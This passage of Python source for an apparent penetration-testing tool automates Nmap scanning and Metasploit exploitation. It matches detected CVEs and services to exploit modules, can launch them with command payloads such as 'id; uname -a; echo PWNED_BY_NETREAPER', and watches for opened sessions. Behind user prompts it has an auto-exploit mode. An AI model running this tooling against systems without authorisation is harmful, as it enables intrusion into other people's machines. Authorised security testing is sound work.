                GP.log(f"  │ ⚠️  No useful data from any API")
            for err in errors:
                GP.log(f"  │ ⚠️  {err}")
            GP.log(f"  └{'─' * 61}")


# ======================================================================
# SMART METASPLOIT MANAGER (v5.2 — feedback loop + 2 fases)
# ======================================================================

class SmartMetasploitManager:
    MSF_CANDIDATE_PORTS = [55553, 55554, 55555, 55556, 55557]

    def __init__(self, scanner):
        self.scanner = scanner
        self.msf_jobs = {}
        self.msf_rpc_port = None
        self.auto_exploit = False
        self.aggressive = False
        self.stop_requested = False

    def _port_in_use(self, port):
        try:
            for c in psutil.net_connections(kind="inet"):
                if c.laddr and c.laddr.port == port and c.status == "LISTEN":
                    return True
        except Exception:
            pass
        return False

    def _try_auth(self, port, password):
        for ssl_flag in (False, True):
            try:
                client = MsfRpcClient(password, port=port, ssl=ssl_flag)
                _ = client.modules.exploits
                return client
            except Exception:
                continue
        return None

    def _spawn_msfrpcd(self, port, password):
        try:
            args = ["msfrpcd", "-P", password, "-n", "-a", "127.0.0.1"]
            if port != 55553:
                args += ["-p", str(port)]
            subprocess.Popen(args, stdout=subprocess.DEVNULL,
                             stderr=subprocess.DEVNULL)
        except FileNotFoundError:
            GP.log("  ❌ 'msfrpcd' not found in PATH.")
            return False
        for i in range(20):
            GP.set_phase_progress(i * 5.0, f"spawn {port}")
            time.sleep(1)
            if self._port_in_use(port):
                client = self._try_auth(port, password)
                if client:
                    self.scanner.msf_client = client
                    GP.log(f"  ✅ msfrpcd running on port {port}.")
                    return True
        GP.log(f"  ❌ msfrpcd did not respond on port {port}.")
        return False

    def obtain_msf_rpc_port(self, password):
        GP.set_phase_progress(5.0, "probe RPC ports")
        for port in self.MSF_CANDIDATE_PORTS:
            if not self._port_in_use(port):
                GP.log(f"  ➕ Port {port} free → launching msfrpcd…")
                GP.set_phase_progress(15.0, f"spawning {port}")
                if self._spawn_msfrpcd(port, password):
                    self.msf_rpc_port = port
                    GP.set_phase_progress(100.0, f"connected {port}")
                    return port
                continue
            GP.log(f"  🔍 Port {port} in use → trying authentication…")
            client = self._try_auth(port, password)
            if client:
                self.scanner.msf_client = client
                self.msf_rpc_port = port
                GP.log(f"  ✅ Reusing existing msfrpcd on port {port}.")
                GP.set_phase_progress(100.0, f"reused {port}")
                return port
        GP.log("  ❌ No RPC candidate responded with that password.")
        return None

    def search_modules(self, query, limit=15):
        if not self.scanner.msf_client:
            return []
        try:
            raw = self.scanner.msf_client.modules.search(query)
        except Exception:
            return []
        if isinstance(raw, list):
            items = raw
        elif isinstance(raw, dict):
            items = []
            for k, v in raw.items():
                if isinstance(v, dict):
                    v.setdefault("fullname", k)
                    items.append(v)
                else:
                    items.append({"fullname": k,
                                  "type": "exploit" if k.startswith("exploit/")
                                          else "auxiliary"})
        else:
            return []
        modules = []
        for item in items:
            if isinstance(item, dict):
                fullname = (item.get("fullname") or item.get("name")
                            or item.get("module") or "").strip()
                if not fullname or "/" not in fullname:
                    continue
                mtype = item.get("type", "")
                if mtype not in ("exploit", "auxiliary"):
                    mtype = "exploit" if fullname.startswith("exploit/") else "auxiliary"
                modules.append({"path": fullname, "type": mtype})
            elif isinstance(item, str) and "/" in item:
                mtype = "exploit" if item.startswith("exploit/") else "auxiliary"
                modules.append({"path": item, "type": mtype})
            if len(modules) >= limit:
                break
        return modules

    def search_modules_advanced(self, cve_short, limit=20):
        queries = [f"cve:{cve_short}", f"ref:{cve_short}"]
        seen, result = set(), []
        for q in queries:
            for m in self.search_modules(q, limit=limit):
                if m["path"] not in seen:
                    seen.add(m["path"])
                    result.append(m)
            if len(result) >= limit:
                break
        return result[:limit]

    def find_exploits_for_service(self, service, product, version, limit=8):
        queries = []
        product_clean = (product or "").strip()
        version_clean = (version or "").strip()
        service_clean = (service or "").strip()
        if product_clean:
            queries.append(f"name:{product_clean}")
        if service_clean and service_clean not in ("tcpwrapped", "unknown"):
            queries.append(f"name:{service_clean}")
        seen, result = set(), []
        for q in queries:
            for m in self.search_modules(q, limit=limit * 2):
                if m["type"] != "exploit":
                    continue
                if m["path"] in seen:
                    continue
                seen.add(m["path"])
                result.append(m)
        return result[:limit]

    def _module_category(self, path):
        if path.startswith("auxiliary/scanner/"): return "scanner"
        if path.startswith("auxiliary/gather/"): return "gather"
        if path.startswith("auxiliary/dos/"): return "dos"
        if path.startswith("auxiliary/admin/"): return "admin"
        if path.startswith("auxiliary/server/"): return "server"
        if path.startswith("exploit/"): return "exploit"
        return "other"

    def _module_references_cve(self, module, cve):
        if not cve:
            return True
        try:
            info = module.info
        except Exception:
            return True
        if not info:
            return True
        refs = info.get("references", [])
        if not refs:
            return True
        cve_upper = cve.upper()
        cve_num = cve_upper.replace("CVE-", "")
        for ref in refs:
            ref_str = str(ref).upper()
            if cve_upper in ref_str:
                return True
            if isinstance(ref, (list, tuple)) and len(ref) >= 2:
                if str(ref[0]).upper() == "CVE" and str(ref[1]).upper() == cve_num:
                    return True
        return False

    def _print_module_info(self, module):
        try:
            info = module.info
            if not info:
                return
            name = info.get("name", "")
            desc = info.get("description", "")
            if name:
                GP.log(f"         📝 {name}")
            if desc:
                lines = [l.strip() for l in desc.split("\n") if l.strip()][:2]
                for line in lines:
                    GP.log(f"            {line[:100]}")
        except Exception:
            pass

    def _set_target_options(self, module, target_port):
        try:
            opts = module.options
            set_host = False
            if "RHOSTS" in opts:
                module["RHOSTS"] = self.scanner.target_ip
                set_host = True
            elif "RHOST" in opts:
                module["RHOST"] = self.scanner.target_ip
                set_host = True
            if not set_host:
                return False
            if "RPORT" in opts and target_port is not None:
                module["RPORT"] = target_port
            if "SSL" in opts:
                svc = _infer_service(target_port, "")
                if target_port == 443 or "https" in svc:
                    module["SSL"] = True
            return True
        except Exception as e:
            GP.log(f"      ⚠️  Error setting options: {e}")
            return False

    def _wait_for_aux_result(self, jid, path, port):
        for _ in range(10):
            time.sleep(1)
            try:
                info = self.scanner.msf_client.jobs.info(jid)
                if info.get("result"):
                    res = str(info["result"])[:500]
                    GP.log(f"      📄 Result: {res[:200]}")
                    self.scanner.scan_results.append({
                        "port": port, "status": "MSF_AUX",
                        "msf_module": path, "msf_result": res,
                        "source": "metasploit",
                    })
                    return
                if not info.get("running"):
                    break
            except Exception:
                pass
        GP.log(f"      ℹ️  Job #{jid} finished with no result output.")

    def smart_run(self, auto_exploit=False, aggressive=False):
        if not self.scanner.msf_client:
            GP.log("  ⚠️  No MSF client → smart_run skipped.")
            return
        self.auto_exploit = auto_exploit
        self.aggressive = aggressive
        self.stop_requested = False
        GP.log("")
        GP.log(f"  🧠 SMART MSF ON {self.scanner.target_ip}")
        GP.log(f"     Auto-exploit : {'✅ ENABLED' if auto_exploit else '❌ dry-run'}")
        GP.log(f"     Aggressive   : {'✅ ENABLED' if aggressive else '❌ disabled (will prompt)'}")
        os_info = self.scanner.os_info
        GP.log(f"     Target OS    : {os_info.get('family', 'unknown').upper()}"
               + (f" / {os_info['distribution']}" if os_info.get("distribution") else "")
               + f"  (confidence {os_info.get('confidence', 0)}%)")

        if self.scanner.device_info:
            DeviceDetector.print_device_info(self.scanner.device_info)

        candidates = []

        # PASO 1: KB vuln modules
        kb_vulns = getattr(self.scanner, '_kb_vulns', [])
        if kb_vulns:
            GP.log(f"\n  ──── KB Vuln Modules (high priority) ────")
        for v in kb_vulns:
            mod_path = v.get("msf_module")
            if not mod_path:
                continue
            cat = self._module_category(mod_path)
            marker = "🎯" if cat == "exploit" else "🔧"
            GP.log(f"  {marker} [{cat:<8}] {mod_path}  (port {v['port']}, "
                   f"{v['cve']}, conf {v['confidence']}%)")
            candidates.append({
                "path": mod_path,
                "type": "exploit" if cat == "exploit" else "auxiliary",
                "port": v["port"], "cve": v["cve"],
                "source": "vuln_kb", "priority": 0,
            })

        # PASO 2: CVEs detectados por Nmap
        cve_ports = {}
        for r in self.scanner.scan_results:
            if r.get("status") == "VULNERABLE":
                text = f"{r.get('vulnerability', '')} {r.get('details', '')}"
                for cve in _extract_cves(text):
                    cve_ports.setdefault(cve, r.get("port"))
        all_cves = sorted(cve_ports.keys())
        GP.log(f"\n  🔎 CVEs detected by Nmap: {all_cves or 'None'}")

        for cve in all_cves:
            GP.log(f"\n  ──── {cve} ────")
            cve_short = _short_cve(cve)
            GP.log(f"  🔍 Querying Metasploit: 'cve:{cve_short}'")
            mods = self.search_modules_advanced(cve_short, limit=15)
            GP.log(f"     → {len(mods)} module(s) found")
            if not mods:
                GP.log(f"     ⚠️  No modules for this CVE")
                continue
            for m in mods:
                cat = self._module_category(m["path"])
                marker = "🎯" if cat == "exploit" else (
                    "🔧" if cat in SAFE_AUXILIARY_CATEGORIES else "⚠️")
                GP.log(f"     {marker} [{cat:<8}] {m['path']}")
                m["cve"] = cve
                m["port"] = cve_ports.get(cve)
                m["priority"] = 1
                candidates.append(m)

        # PASO 3: Port-specific modules
        open_ports_set = set(self.scanner.open_ports)
        port_modules_found = False
        for port in sorted(open_ports_set):
            if port in PORT_MODULE_MAP:
                if not port_modules_found:
                    GP.log(f"\n  ──── Port-specific modules ────")
                    port_modules_found = True
                for path in PORT_MODULE_MAP[port]:
                    cat = self._module_category(path)
                    if cat == "dos":
                        continue
                    marker = "🎯" if cat == "exploit" else "🔧"
                    GP.log(f"  {marker} [{cat:<8}] {path}  (port {port})")
                    candidates.append({
                        "path": path,
                        "type": "exploit" if cat == "exploit" else "auxiliary",
                        "port": port, "source": "port_map", "priority": 2,
                    })

        # PASO 4: Service scanners
        servicios = set()
        for r in self.scanner.scan_results:
            if r.get("status") in ("OPEN", "OPEN (Nmap)"):
                svc = _infer_service(r.get("port"), (r.get("service") or "").lower())
                if svc:
                    servicios.add((r["port"], svc))
        if servicios:
            GP.log(f"\n  ──── Service scanners (auto-run) ────")
        for port, svc in sorted(servicios):
            if svc in SERVICE_MODULE_MAP:
                path = SERVICE_MODULE_MAP[svc]
                if not any(c["path"] == path and c.get("port") == port
                           for c in candidates):
                    GP.log(f"  🔧 [scanner ] {path}  (port {port})")
                    candidates.append({"path": path, "type": "auxiliary",
                                       "port": port, "source": "service",
                                       "priority": 3})

        # PASO 5: Exploit discovery by product/version
        # FIX: self.scanner.scan_results (no self.scan_results)
        service_details = []
        for r in self.scanner.scan_results:
            if r.get("status") == "OPEN (Nmap)":
                service_details.append({
                    "port": r.get("port"),
                    "service": r.get("service", "") or "",
                    "product": r.get("product", "") or "",
                    "version": r.get("version", "") or "",
                })
        if service_details:
            GP.log(f"\n  ──── Exploit discovery by product/version ────")
        for svc_info in service_details:
            port = svc_info["port"]
            product = svc_info["product"]
            version = svc_info["version"]
            service = svc_info["service"]
            label = f"{product} {version}".strip() or service
            if not label:
                continue
            GP.log(f"\n  🔍 [{label}] (port {port})")
            exploits = self.find_exploits_for_service(service, product, version, limit=6)
            if not exploits:
                GP.log(f"     ℹ️  No matching exploits")
                continue
            for m in exploits:
                cat = self._module_category(m["path"])
                GP.log(f"     🎯 [{cat:<8}] {m['path']}")
                m["port"] = port
                m["service"] = service
                m["source"] = "product"
                m["priority"] = 2
                candidates.append(m)

        # Deduplicar y ordenar por prioridad
        candidates.sort(key=lambda x: (
            x.get("priority", 5),
            0 if x["type"] == "exploit" else 1,
            x["path"]))
        seen, unique = set(), []
        for m in candidates:
            key = (m["path"], m.get("port"))
            if key not in seen:
                seen.add(key)
                unique.append(m)

        GP.log(f"\n  🎯 Total candidate modules: {len(unique)}")
        if not unique:
            GP.set_phase_progress(100.0, "no modules")
            GP.log("  → No applicable modules.")
            return

        recon_mods = [m for m in unique if m["type"] == "auxiliary"
                      and self._module_category(m["path"]) in SAFE_AUXILIARY_CATEGORIES]
        exploit_mods = [m for m in unique if m not in recon_mods]

        total_mods = len(unique)
        per_module = 100.0 / max(1, total_mods)
        idx = 0

        # Fase A: Recon — try/except por módulo para que un fallo no tumbe el flujo
        if recon_mods:
            GP.log(f"\n  ──── Phase A: Reconnaissance ({len(recon_mods)} modules) ────")
        for m in recon_mods:
            if self.stop_requested:
                break
            base = idx * per_module
            def local_gp(pct, suffix, _base=base, _pm=per_module):
                GP.set_phase_progress(_base + pct * _pm / 100.0, suffix)
            local_gp(0.0, f"RECON {idx+1}/{total_mods}")
            try:
                status = self._execute_module(m, gp_update=local_gp)
            except Exception as e:
                GP.log(f"      ❌ Module crashed: {e}")
                status = "ERROR"
            idx += 1
            if status == "QUIT":
                self.stop_requested = True
                break

        # Feedback loop
        if not self.stop_requested:
            try:
                feedback_mods = self._feedback_search()
            except Exception as e:
                GP.log(f"      ⚠️  Feedback search failed: {e}")
                feedback_mods = []
            if feedback_mods:
                GP.log(f"\n  ──── Feedback: {len(feedback_mods)} new modules from recon ────")
                for m in feedback_mods:
                    key = (m["path"], m.get("port"))
                    if key not in seen:
                        seen.add(key)
                        exploit_mods.append(m)
                        unique.append(m)
                total_mods = len(unique)
                per_module = 100.0 / max(1, total_mods)

        # Fase B: Exploits
        if exploit_mods and not self.stop_requested:
            GP.log(f"\n  ──── Phase B: Exploitation ({len(exploit_mods)} modules) ────")
        for m in exploit_mods:
            if self.stop_requested:
                break
            base = idx * per_module
            def local_gp(pct, suffix, _base=base, _pm=per_module):
                GP.set_phase_progress(_base + pct * _pm / 100.0, suffix)
            local_gp(0.0, f"EXPLOIT {idx+1}/{total_mods}")
            try:
                status = self._execute_module(m, gp_update=local_gp)
            except Exception as e:
                GP.log(f"      ❌ Module crashed: {e}")
                status = "ERROR"
            idx += 1
            if status == "QUIT":
                self.stop_requested = True
                break

    def _feedback_search(self):
        new_mods = []
        discovered_products = set()
        for r in self.scanner.scan_results:
            if r.get("status") == "MSF_AUX" and r.get("msf_result"):
                result_text = r["msf_result"].lower()
                for prod_key in ("micro_httpd", "nginx", "apache", "lighttpd",
                                 "openresty", "caddy", "iis", "tomcat",
                                 "gunicorn", "uvicorn", "simplehttp",
                                 "rompager", "upnp", "miniupnpd", "rompager"):
                    if prod_key in result_text:
                        discovered_products.add(prod_key)

        if not discovered_products:
            return new_mods

        GP.log(f"     🔍 Feedback: products discovered via MSF: {discovered_products}")
        for prod in discovered_products:
            exploits = self.find_exploits_for_service("", prod, "", limit=4)
            for m in exploits:
                m["source"] = "feedback"
                m["priority"] = 2
                for r in self.scanner.scan_results:
                    if r.get("status") == "MSF_AUX" and \
                       prod.lower() in (r.get("msf_result") or "").lower():
                        m["port"] = r["port"]
                        break
                new_mods.append(m)
                GP.log(f"     🎯 [feedback] {m['path']} ({prod})")

        return new_mods

    def _execute_module(self, mod, gp_update=None):
        path = mod["path"]
        mtype = mod["type"]
        target_port = mod.get("port")
        cve = mod.get("cve", "")

        if target_port is None:
            for r in self.scanner.scan_results:
                if r.get("status") in ("OPEN", "OPEN (Nmap)"):
                    target_port = r["port"]
                    break
        if target_port is None:
            if gp_update: gp_update(100.0, "no target")
            return "SKIP"

        try:
            module = self.scanner.msf_client.modules.use(mtype, path)
        except Exception as e:
            GP.log(f"\n  ❌ Could not load {path}: {e}")
            if gp_update: gp_update(100.0, "load fail")
            return "SKIP"

        if cve and not self._module_references_cve(module, cve):
            GP.log(f"\n  ⏭️  {path}: refs do not include {cve} → false positive")
            if gp_update: gp_update(100.0, "CVE mismatch")
            return "SKIP"

        cat = self._module_category(path)
        if mtype == "auxiliary" and cat in SAFE_AUXILIARY_CATEGORIES:
            GP.log(f"\n  ▶️  [auto] {path}  → port {target_port}")
            self._print_module_info(module)
            if not self._set_target_options(module, target_port):
                if gp_update: gp_update(100.0, "no RHOSTS")
                return "SKIP"
            self._run_auxiliary(module, path, target_port, (target_port, path))
            return "OK"

        if mtype == "auxiliary":
            GP.log(f"\n  ⚠️  [{cat.upper()}] {path}")
            GP.log(f"      Target : {self.scanner.target_ip}:{target_port}")
            if cve:
                GP.log(f"      CVE    : {cve}")
            self._print_module_info(module)
            if not self.aggressive:
                GP.clear_bar()
                resp = input(
                    "      Run? [y=run / N=skip / q=quit all]: "
                ).strip().lower()
                if resp == "q":
                    if gp_update: gp_update(100.0, "user quit")
                    return "QUIT"
                if resp != "y":
                    if gp_update: gp_update(100.0, "skipped")
                    return "SKIP"
            if not self._set_target_options(module, target_port):
                if gp_update: gp_update(100.0, "no RHOSTS")
                return "SKIP"
            self._run_auxiliary(module, path, target_port, (target_port, path))
            return "OK"

        GP.log(f"\n  💥 EXPLOIT CANDIDATE")
        GP.log(f"      Module : {path}")
        GP.log(f"      Target : {self.scanner.target_ip}:{target_port}")
        if cve:
            GP.log(f"      CVE    : {cve}")
        GP.log(f"      Risk   : {'HIGH (DoS/admin)' if cat in ('dos','admin') else 'standard'}")
        self._print_module_info(module)
        GP.clear_bar()
        resp = input(
            "      Run this exploit? [y=run / N=skip / q=quit all]: "
        ).strip().lower()
        if resp == "q":
            if gp_update: gp_update(100.0, "user quit")
            return "QUIT"
        if resp != "y":
            if gp_update: gp_update(100.0, "skipped")
            return "SKIP"
        if not self._set_target_options(module, target_port):
            if gp_update: gp_update(100.0, "no RHOSTS")
            return "SKIP"

        # FIX: hasattr en vez de module.check_supported (que no existe)
        has_check = hasattr(module, 'check') and callable(getattr(module, 'check', None))
        if not has_check:
            GP.log(f"      ⚠️  This exploit has NO check support.")
            GP.clear_bar()
            resp = input(
                f"      May CRASH {self.scanner.target_ip}:{target_port}. "
                f"Launch anyway? [y/N]: ").strip().lower()
            if resp != "y":
                if gp_update: gp_update(100.0, "cancelled")
                return "SKIP"
        else:
            GP.log(f"      🔍 Running check()…")
            try:
                check_result = module.check()
                GP.log(f"      📊 Check result: {check_result}")
                is_vuln = False
                if isinstance(check_result, dict):
                    status = str(check_result.get("status", "")).lower()
                    is_vuln = "vulnerable" in status or status == "appears"
                if not is_vuln and not self.aggressive:
                    GP.clear_bar()
                    resp = input(f"      Target may not be vulnerable. Launch anyway? [y/N]: ").strip().lower()
                    if resp != "y":
                        if gp_update: gp_update(100.0, "check failed")
                        return "SKIP"
            except Exception as e:
                GP.log(f"      ⚠️  Check failed: {e}")

        if not self.auto_exploit:
            GP.log(f"      🔒 Auto-exploit disabled → recording dry-run only.")
            self.scanner.scan_results.append({
                "port": target_port, "status": "MSF_DRYRUN",
                "msf_module": path, "check_result": "VULNERABLE (dry-run)",
                "source": "metasploit",
            })
            if gp_update: gp_update(100.0, "dry-run")
            return "OK"

        self._configure_safe_payload(module)
        GP.log(f"      💥 LAUNCHING against {self.scanner.target_ip}:{target_port}")
        if gp_update: gp_update(30.0, "launching")
        try:
            res = module.execute()
            jid = res.get("job_id") if isinstance(res, dict) else None
            if jid is not None:
                self.msf_jobs[(target_port, path)] = jid
                GP.log(f"      ✔️  Job #{jid} launched.")
                self._wait_for_exploit_result(jid, path, target_port)
            else:
                GP.log(f"      ℹ️  Module executed inline (no job): {res}")
        except Exception as e:
            GP.log(f"      ❌ Exploit failed: {e}")
            if gp_update: gp_update(100.0, "exec fail")
        return "OK"

    def _run_auxiliary(self, module, path, target_port, key):
        try:
            missing = getattr(module, 'missing_required', None)
            if missing:
                GP.log(f"      ⚠️  Missing options: {missing} → skipped.")
                return
        except Exception:
            pass
        try:
            res = module.execute()
            jid = res.get("job_id") if isinstance(res, dict) else None
            if jid is None:
                GP.log(f"      ⚠️  No job returned: {res}")
                return
            self.msf_jobs[key] = jid
            GP.log(f"      ✔️  Job #{jid} launched.")
            self._wait_for_aux_result(jid, path, target_port)
        except Exception as e:
            GP.log(f"      ❌ Auxiliary error: {e}")

    def _configure_safe_payload(self, module):
        try:
            if "PAYLOAD" not in module.options:
                GP.log("      ℹ️  Module has no PAYLOAD option.")
                return
            family = self.scanner.os_info.get("family", "unknown")
            if family == "windows":
                module["PAYLOAD"] = "cmd/windows/generic"
                if "CMD" in module.options:
                    module["CMD"] = "whoami & hostname & echo PWNED_BY_NETREAPER"
                GP.log("      🎯 Payload: cmd/windows/generic")
            else:
                module["PAYLOAD"] = "cmd/unix/generic"
                if "CMD" in module.options:
                    module["CMD"] = "id; uname -a; echo PWNED_BY_NETREAPER"
                GP.log("      🎯 Payload: cmd/unix/generic")
        except Exception as e:
            GP.log(f"      ⚠️  Error configuring payload: {e}")

    def _wait_for_exploit_result(self, jid, path, port, timeout=20):
        GP.log(f"      ⏳ Waiting for exploit result (max {timeout}s)…")
        start = time.time()
        result_data, session_created = None, False
        while time.time() - start < timeout:
            time.sleep(2)
            try:
                info = self.scanner.msf_client.jobs.info(jid)
                if info.get("result"):
                    result_data = info["result"]
                    GP.log(f"      📄 Result: {str(result_data)[:200]}")
                    break
                if not info.get("running"):
                    GP.log(f"      ℹ️  Job finished (no result output)")
                    break
            except Exception:
                pass
            try:
                sessions = self.scanner.msf_client.sessions.list
                if sessions:
                    session_created = True
                    GP.log(f"      🎉 SESSION OPENED: {list(sessions.keys())}")
                    break
            except Exception:
                pass
        if result_data or session_created:
            self.scanner.scan_results.append({
                "port": port, "status": "MSF_EXPLOIT",
                "msf_module": path,
                "msf_result": str(result_data)[:500] if result_data else "session created",
                "session": session_created, "source": "metasploit",
            })
        else:
            self.scanner.scan_results.append({
                "port": port, "status": "MSF_EXPLOIT_NO_RESULT",
                "msf_module": path, "msf_result": "timeout / no session",
                "source": "metasploit",
            })

    def cleanup_jobs(self):
        if not self.scanner.msf_client or not self.msf_jobs:
            return
        GP.log("\n  🧹 Stopping pending jobs…")
        for (port, mod), jid in list(self.msf_jobs.items()):
            try:
                self.scanner.msf_client.jobs.stop(jid)
                GP.log(f"      🛑 Job #{jid} ({mod}@{port}) stopped.")
            except Exception:
                pass
        self.msf_jobs.clear()


# ======================================================================
# ADVANCED NETWORK SCANNER
# ======================================================================

class AdvancedNetworkScanner:
    _NEGATIVE_HINTS = (
        "COULDN'T FIND", "COULD NOT FIND", "NOT VULNERABLE",
        "NO VULNERABILITIES", "APPEARS TO BE SECURE", "NOT AFFECTED",
    )

    def __init__(self, target_ip, port_range, max_threads=200):
        self.target_ip = target_ip
        self.port_start, self.port_end = port_range
        self.max_threads = max_threads
        self.open_ports = []
        self.scan_results = []
        self.captured_packets = []
        self.sniffing_active = False
        self.sniff_thread = None
        self.msf_client = None
        self.manager = SmartMetasploitManager(self)
        self.enricher = CVEEnricher()
        self.watchdog = ScanWatchdog()
        self._port_states = {}
        self._nmap_os_matches = []
        self.os_info = {"family": "unknown", "distribution": "",
                        "confidence": 0, "evidence": []}
        self.device_info = None
        self._kb_vulns = []

    @staticmethod
    def _has_raw_socket_permission():
        if os.name == "nt":
            return True
        try:
            return os.geteuid() == 0
        except AttributeError:
            return True

    def _check_port(self, port):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(0.5)
        try:
            res = sock.connect_ex((self.target_ip, port))
            return port, "OPEN" if res == 0 else "CLOSED"
        except socket.timeout:
            return port, "TIMEOUT"
        except Exception as e:
            return port, f"ERROR ({e})"
        finally:
            sock.close()

    def _socket_fallback_scan(self, workers_override=None):
        GP.log(f"  🔌 Socket fallback scan ({self.port_start}-{self.port_end})")
        ports = list(range(self.port_start, self.port_end + 1))
        open_ports = set()
        total = len(ports)
        completed = 0
        self._port_states = {}
        workers = workers_override or min(max(self.max_threads, 200), 500)
        GP.log(f"     Using {workers} workers (auto-scaled for fallback)")
        t0 = time.time()
        with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as ex:
            futures = {ex.submit(self._check_port, p): p for p in ports}
            for f in concurrent.futures.as_completed(futures):
                port, status = f.result()
                self._port_states[port] = status
                completed += 1
                if status == "OPEN":
                    GP.log(f"  ✅ Port {port:<5} → OPEN (socket)")
                    open_ports.add(port)
                if completed % 500 == 0 or completed == total:
                    pct = completed * 100 / total
                    GP.set_phase_progress(pct,
                                          f"fallback {completed}/{total} · {len(open_ports)} open")
        GP.log(f"     Fallback completed in {time.time() - t0:.1f}s")
        return open_ports

    def _is_real_vuln(self, output: str) -> bool:
        up = output.upper()
        if any(h in up for h in self._NEGATIVE_HINTS):
            return False
        return "VULNERABLE" in up

    def scan_ports(self, verbose=None):
        _header(f"🔎 SMART NMAP PORT SCAN ON {self.target_ip}")
        total = self.port_end - self.port_start + 1
        GP.log(f"  Target   : {self.target_ip}")
        GP.log(f"  Range    : {self.port_start}–{self.port_end}  ({total} ports)")
        GP.log(f"  Threads  : {self.max_threads} (socket fallback auto-scaled)")

        GP.enter_phase("Diagnostics", 5.0)
        diag = NetworkDiagnostics.run_all(self.target_ip)

        if diag.get("self_scan"):
            GP.log(f"\n  🛑 WARNING: {self.target_ip} is THIS machine's IP.")
            GP.log(f"     Scanning yourself. Results will reflect local services only.")

        expected_min = max(2, int(total / 2500))
        use_nmap = diag.get("nmap_binary") and diag.get("python_nmap")
        open_ports = set()

        if use_nmap:
            self.watchdog.start("Nmap Phase 1 (fast discovery)",
                                hard_timeout=max(300, expected_min * 5),
                                expected_min_seconds=expected_min)
            try:
                GP.enter_phase("Port Discovery", 15.0)
                scanner = SmartNmapPortScanner(self.target_ip,
                                               verbose=True,
                                               watchdog=self.watchdog)
                open_ports = scanner.fast_discovery(
                    (self.port_start, self.port_end))
                self.watchdog.check()
                self.watchdog.finish()
            except TimeoutError as e:
                self.watchdog.error(str(e))
                open_ports = set()
            except Exception as e:
                self.watchdog.error(f"Nmap phase 1 crashed: {e}")
                open_ports = set()
        else:
            GP.log(f"\n  ⚠️  Nmap unusable — falling back to socket scan")
            self.watchdog.warn("Nmap unavailable")
            open_ports = set()

        if not open_ports and diag.get("tcp_probe"):
            self.watchdog.warn(
                f"Nmap reported 0 open ports, but TCP probe found "
                f"{sorted(diag['tcp_probe'].keys())} — trusting TCP probe")
            GP.enter_phase("Socket Fallback", 15.0)
            open_ports = self._socket_fallback_scan()
        elif not open_ports:
            if use_nmap:
                self.watchdog.warn(
                    "Nmap returned 0 ports — running socket fallback as second opinion")
            GP.enter_phase("Socket Fallback", 15.0)
            open_ports = self._socket_fallback_scan()

        if open_ports:
            GP.log(f"\n  ✅ Final open ports: {sorted(open_ports)}")
            for p in sorted(open_ports):
                self.open_ports.append(p)
                self.scan_results.append({
                    "port": p, "status": "OPEN", "source": "nmap"})
        else:
            GP.log(f"\n  ⚠️  No open ports detected by any method")

        if open_ports:
            expected_min2 = max(3, len(open_ports) * 2)
            self.watchdog.start("Nmap Phase 2 (service + vuln)",
                                hard_timeout=max(900, expected_min2 * 6),
                                expected_min_seconds=expected_min2)
            try:
                GP.enter_phase("Service + Vuln", 40.0)
                scanner = SmartNmapPortScanner(self.target_ip,
                                               verbose=True,
                                               watchdog=self.watchdog)
                results, os_matches = scanner.service_detection(open_ports)
                self._nmap_os_matches = os_matches
                self.watchdog.finish()
            except TimeoutError as e:
                self.watchdog.error(str(e))
                results, os_matches = {}, []
            except Exception as e:
                self.watchdog.error(f"Nmap phase 2 crashed: {e}")
                results, os_matches = {}, []
            for port, info in sorted(results.items()):
                banner = f"{info['service']} {info['product']} {info['version']}".strip()
                GP.log(f"  • Port {port}: {banner}")
                self.scan_results.append({
                    "port": port, "status": "OPEN (Nmap)",
                    "service": info["service"],
                    "product": info["product"],
                    "version": info["version"],
                    "source": "nmap",
                })
                for sname, raw in info.get("scripts", {}).items():
                    out = raw if isinstance(raw, str) else str(raw)
                    if self._is_real_vuln(out):
                        GP.log(f"      ⚠️  [{sname}] → VULNERABLE")
                        self.scan_results.append({
                            "port": port, "status": "VULNERABLE",
                            "vulnerability": sname,
                            "details": out[:1000], "source": "nmap",
                        })
                    else:
                        self.scan_results.append({
                            "port": port, "status": "INFO",
                            "vulnerability": sname,
                            "details": out[:500], "source": "nmap",
                        })

        self.os_info = self.detect_os()
        fam = self.os_info["family"].upper()
        dist = f" / {self.os_info['distribution']}" if self.os_info["distribution"] else ""
        GP.log(f"  🖥️  Detected OS: {fam}{dist}  (confidence {self.os_info['confidence']}%)")

        # Smart Vuln Detection (KB local)
        GP.log(f"\n  🛡️  Smart Vuln Detection (local KB)")
        kb_findings, kb_device = VulnKnowledgeBase.analyze(
            sorted(open_ports) if open_ports else [],
            self.scan_results)
        self._kb_vulns = kb_findings
        if kb_findings:
            for f in kb_findings:
                sev_icon = {"CRITICAL": "🔴", "HIGH": "🟠", "MEDIUM": "🟡",
                            "LOW": "🟢"}.get(f["severity"], "⚪")
                msf_note = f" → MSF: {f['msf_module']}" if f.get("msf_module") else ""
                GP.log(f"     {sev_icon} [{f['severity']:<8}] port {f['port']:<6} "
                       f"{f['cve']}: {f['title']} "
                       f"(conf {f['confidence']}%{msf_note})")
                self.scan_results.append({
                    "port": f["port"],
                    "status": "VULNERABLE" if f["confidence"] >= 60 else "POTENTIAL_VULN",
                    "vulnerability": f"{f['cve']}: {f['title']}",
                    "details": f.get("description", ""),
                    "severity": f["severity"],
                    "cvss": f.get("cvss"),
                    "confidence": f["confidence"],
                    "msf_module": f.get("msf_module"),
                    "source": f["source"],
                })
            GP.log(f"     → {len(kb_findings)} finding(s) from local KB "
                   f"({sum(1 for f in kb_findings if f['severity'] == 'CRITICAL')} critical, "
                   f"{sum(1 for f in kb_findings if f['severity'] == 'HIGH')} high)")
        else:
            GP.log(f"     → No known vulnerabilities matched for these ports/services")

        # Device fingerprint por KB
        if kb_device:
            self.device_info = {
                "type": kb_device["type"],
                "confidence": kb_device["confidence"],
                "device_class": kb_device["device_class"],
                "mac": diag.get("mac"),
                "oui": diag.get("oui"),
                "source": "port_signatures",
            }
            GP.log(f"\n  📱 Device (port fingerprint): {kb_device['name']} "
                   f"({kb_device['confidence']}%)")
        else:
            self.device_info = DeviceDetector.classify_device(
                diag.get("mac"), self.scan_results, self.os_info,
                target_ip=self.target_ip,
                open_ports=sorted(open_ports) if open_ports else None)

        GP.log(f"\n  📱 Device Detection:")
        DeviceDetector.print_device_info(self.device_info)

        self._print_range_summary()
        self.watchdog.summary()
        if not open_ports:
            self._explain_zero_result(diag)

    def _explain_zero_result(self, diag):
